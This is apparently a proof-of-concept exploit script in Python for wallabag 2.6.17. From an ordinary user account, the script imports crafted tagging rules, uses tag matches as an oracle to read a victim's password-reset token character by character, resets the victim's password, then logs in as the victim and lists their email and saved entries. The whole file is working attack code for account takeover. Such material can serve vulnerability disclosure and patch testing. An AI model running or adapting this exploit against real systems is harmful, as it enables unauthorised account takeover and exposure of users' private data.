#!/usr/bin/env python3
"""wallabag 2.6.17: account takeover through unvalidated imported tagging rules.

The attacker is an ordinary registered user. Inputs: the attacker's own login, the victim's
username, and one tag label the victim uses. Everything is done over HTTP as the attacker
or without a session. Python standard library only.

usage: ATTACKER_PASSWORD=... poc.py --base http://127.0.0.1:8080 \
           --attacker alice --victim bob --tag recipes [--new-password-file PATH]
"""
import argparse, http.cookiejar, json, os, re, secrets, sys, urllib.parse, urllib.request

ALPHABET = "-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz"  # byte order

class Session:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.count = 0
    def req(self, method, path, data=None, headers=None):
        self.count += 1
        r = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        try:
            with self.opener.open(r, timeout=60) as resp:
                return resp.status, resp.geturl(), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.geturl(), e.read().decode("utf-8", "replace")
    def form(self, path, fields):
        return self.req("POST", path, urllib.parse.urlencode(fields).encode(), {"Content-Type": "application/x-www-form-urlencoded"})
    def login(self, user, password):
        _, _, page = self.req("GET", "/login")
        tok = re.search(r'name="_csrf_token" value="([^"]+)"', page).group(1)
        _, url, _ = self.form("/login_check", {"_username": user, "_password": password, "_csrf_token": tok})
        return "/login" not in url

def field(page, name):
    return re.search(r'name="%s" value="([^"]+)"' % re.escape(name), page).group(1)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True); ap.add_argument("--attacker", required=True)
    ap.add_argument("--victim", required=True); ap.add_argument("--tag", required=True)
    ap.add_argument("--new-password-file")
    a = ap.parse_args()
    pw = os.environ["ATTACKER_PASSWORD"]
    # entries.first is the oldest entry carrying the tag, so the victim must have tagged the label before the attacker.
    PATH = "tags.first.entries.first.user"
    rid = secrets.token_hex(3)  # unique tag labels per run, so rules left from an earlier run cannot interfere

    print("== ATTACK (attacker session and anonymous requests only) ==")
    s = Session(a.base)
    assert s.login(a.attacker, pw), "attacker login failed"
    print("[1] logged in as attacker %r" % a.attacker)

    # The attacker's own API client and token (any user can create one under /developer).
    _, _, page = s.req("GET", "/developer/client/create")
    _, _, out = s.form("/developer/client/create", {"client[name]": "poc", "client[redirect_uris]": "", "client[_token]": field(page, "client[_token]")})
    cid = re.search(r"<code>(\d+_[a-z0-9]+)</code>", out).group(1)
    csec = re.search(r"<code>([a-z0-9]{30,})</code>", out).group(1)
    _, _, t = s.form("/oauth/v2/token", {"grant_type": "password", "client_id": cid, "client_secret": csec, "username": a.attacker, "password": pw})
    bearer = {"Authorization": "Bearer " + json.loads(t)["access_token"], "Content-Type": "application/json"}

    body = "<p>Attacker's own entry. Its only purpose is to carry the shared tag.</p>"
    _, _, e = s.req("POST", "/api/entries.json", json.dumps({"url": "http://attacker-entry.example/%s" % secrets.token_hex(4), "title": "poc", "content": body, "tags": a.tag}).encode(), bearer)
    entry_id = json.loads(e)["id"]
    print("[2] created own entry %d with tag %r" % (entry_id, a.tag))

    state = {"n": 0}
    def ask(rules):
        """rules: {tag_label: rule}. Import them, re-run tagging on the own entry, return the labels that matched."""
        _, _, cfg = s.req("GET", "/config")
        tok = field(cfg, "upload_tagging_rule_file[_token]")
        rules = {rid + l: r for l, r in rules.items()}
        doc = json.dumps([{"rule": r, "tags": [l]} for l, r in rules.items()])
        b = "----pocboundary"
        parts = ('--%s\r\nContent-Disposition: form-data; name="upload_tagging_rule_file[file]"; filename="rules.json"\r\nContent-Type: application/json\r\n\r\n%s\r\n'
                 '--%s\r\nContent-Disposition: form-data; name="upload_tagging_rule_file[import]"\r\n\r\n\r\n'
                 '--%s\r\nContent-Disposition: form-data; name="upload_tagging_rule_file[_token]"\r\n\r\n%s\r\n--%s--\r\n') % (b, doc, b, b, tok, b)
        s.req("POST", "/config", parts.encode(), {"Content-Type": "multipart/form-data; boundary=" + b})
        state["n"] += 1
        _, _, r = s.req("PATCH", "/api/entries/%d.json" % entry_id, json.dumps({"content": body + "<p>%d</p>" % state["n"]}).encode(), bearer)
        return {l[len(rid):] for l in {t["label"] for t in json.loads(r)["tags"]} & set(rules)}

    got = ask({"pre-victim": '%s.username = "%s"' % (PATH, a.victim), "pre-control": '%s.username = "%s"' % (PATH, a.attacker)})
    print("[3] precondition: first entry on tag %r belongs to %r: %s (control rule for attacker name matched: %s)" % (a.tag, a.victim, "pre-victim" in got, "pre-control" in got))
    if got != {"pre-victim"}:
        sys.exit("precondition not met: the victim does not own the first entry carrying this tag")

    got = ask({"rst-null": "%s.confirmationToken = null" % PATH})
    print("[4] victim reset token is null before the reset request: %s" % ("rst-null" in got))

    anon = Session(a.base)
    st, _, _ = anon.form("/resetting/send-email", {"username": a.victim})
    print("[5] anonymous password reset request for %r sent (HTTP %d). The mail goes to the victim; the attacker never sees it." % (a.victim, st))

    token = ""
    for pos in range(64):
        rules = {"k%dx%d" % (pos, i): '%s.confirmationToken >= "%s"' % (PATH, token + c) for i, c in enumerate(ALPHABET)}
        hit = ask(rules)
        if not hit:
            break
        token += ALPHABET[max(int(l.split("x")[1]) for l in hit)]
        sys.stdout.write("\r[6] reading reset token through the tag oracle: %d characters" % len(token)); sys.stdout.flush()
    print()
    got = ask({"tok-eq": '%s.confirmationToken = "%s"' % (PATH, token), "tok-ne": '%s.confirmationToken = "%s"' % (PATH, token[:-1] + ("A" if token[-1] != "A" else "B"))})
    print("[7] recovered token %s... (%d chars); equality rule matched: %s, altered-token control matched: %s" % (token[:6], len(token), "tok-eq" in got, "tok-ne" in got))
    if got != {"tok-eq"}:
        sys.exit("token not recovered")

    newpw = secrets.token_urlsafe(18)
    st, _, page = anon.req("GET", "/resetting/reset/" + token)
    names = re.findall(r'name="(fos_user_resetting_form\[[^"]+)"', page)
    fields = {n: (field(page, n) if "_token" in n else newpw) for n in names}
    st2, url, _ = anon.form("/resetting/reset/" + token, fields)
    print("[8] opened the reset form with the token (HTTP %d) and set a new password (HTTP %d, landed on %s)" % (st, st2, urllib.parse.urlsplit(url).path))
    if a.new_password_file:
        with open(a.new_password_file, "w") as f: f.write(newpw)
        os.chmod(a.new_password_file, 0o600)

    print("== EFFECT (attacker logs in as the victim with the new password) ==")
    v = Session(a.base)
    ok = v.login(a.victim, newpw)
    _, _, cfg = v.req("GET", "/config")
    who = re.search(r'id="update_user_email"[^>]*value="([^"]*)"', cfg) or re.search(r'value="([^"]*@[^"]*)"', cfg)
    _, _, lst = v.req("GET", "/all/list")
    titles = [re.sub(r"\s+", " ", t).strip() for t in re.findall(r'class="card-title[^"]*"[^>]*>\s*<a[^>]*title="([^"]*)"', lst)]
    print("[9] login as %r with attacker-chosen password: %s" % (a.victim, ok))
    print("    account email shown on /config: %s" % (who.group(1) if who else "(not found)"))
    print("    victim entries visible to the attacker: %s" % (titles or "(none parsed)"))
    print("requests sent: attacker %d, anonymous %d" % (s.count, anon.count))

if __name__ == "__main__":
    main()
